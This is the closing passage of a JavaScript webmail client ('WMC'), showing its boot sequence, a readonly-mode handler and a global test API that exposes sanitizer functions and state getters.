    if (typeof window.tool.onReadonlyChange === 'function') {
      window.tool.onReadonlyChange(function (isReadOnly) {
        isReadOnlyMode = !!isReadOnly;
        derivePermissions();
        renderPermissionUi();
        if (selectedMessage) renderReader();
        updateComposeSendState();
        renderList();
      });
    }
  }

  function finishBoot() {
    if (isBooted) return;
    isBooted = true;
    renderPermissionUi();
    reloadActiveMailboxView();
    setupAutoRefreshTimer();
    console.log('[WMC] boot complete build=' + TOOL_BUILD + ' profiles=' + workspaceState.mailboxProfiles.length + ' connections=' + connectorState.connections.length);
  }

  function boot(initialValue) {
    if (isBooted) return;
    currentUser = null;
    loadCurrentUser();
    workspaceState = normalizeWorkspace(initialValue);
    lastStagedWorkspaceJson = JSON.stringify(initialValue || {});
    lastPersistedWorkspaceJson = lastStagedWorkspaceJson;
    activeMailboxProfileId = workspaceState.ui.lastMailboxProfileId || (workspaceState.mailboxProfiles[0] ? workspaceState.mailboxProfiles[0].id : '');
    updateBuildBadgeAndStaticUi();
    applyTheme();
    renderProfileSelect();
    wireToolEvents();
    setupEventListeners();
    discoverConnections(function () { finishBoot(); });
    setTimeout(function () { finishBoot(); }, 1500);
  }

  /* ── Test and debugging API (read/test only, no secrets) ── */
  window.WMC_TEST_API = {
    build: TOOL_BUILD,
    sanitizeEmailHtml: sanitizeEmailHtml,
    sanitizeInlineStyle: sanitizeInlineStyle,
    isSafeLinkUrl: isSafeLinkUrl,
    classifyEmailImageSource: classifyEmailImageSource,
    normalizeWorkspace: normalizeWorkspace,
    estimateWorkspaceBytes: estimateWorkspaceBytes,
    buildEmailFrameDocument: buildEmailFrameDocument,
    providerCall: providerCall,
    getProviderCapability: getProviderCapability,
    getProviderDescriptor: getProviderDescriptor,
    getProviderErrorCodes: function () { return Object.keys(PROVIDER_ERROR_MESSAGES); },
    getWorkspace: function () { return workspaceState; },
    getActiveProfile: getActiveMailboxProfile,
    getSelectedMessage: function () { return selectedMessage; },
    getComposeState: function () { return composeState; },
    getPermissions: function () { return permissions; },
    getConnections: function () { return connectorState.connections; },
    getMessageHeaders: function () { return messageHeaders; },
    getFolderList: function () { return folderList; },
    runWorkspaceTransaction: runWorkspaceTransaction,
    saveDraft: saveComposeDraft,
    openCompose: openCompose,
    openContactsModal: openContactsModal,
    openSettingsModal: openSettingsModal,
    openAdminModal: openAdminModal,
    reloadActiveMailboxView: reloadActiveMailboxView,
    refreshActiveFolderSilently: refreshActiveFolderSilently
  };

  if (window.tool && typeof window.tool.onReady === 'function') {
    window.tool.onReady(function (initialValue) { boot(initialValue); });
  } else {
    console.warn('[WMC] window.tool.onReady is unavailable - running with an empty workspace.');
    boot(undefined);
  }
})();
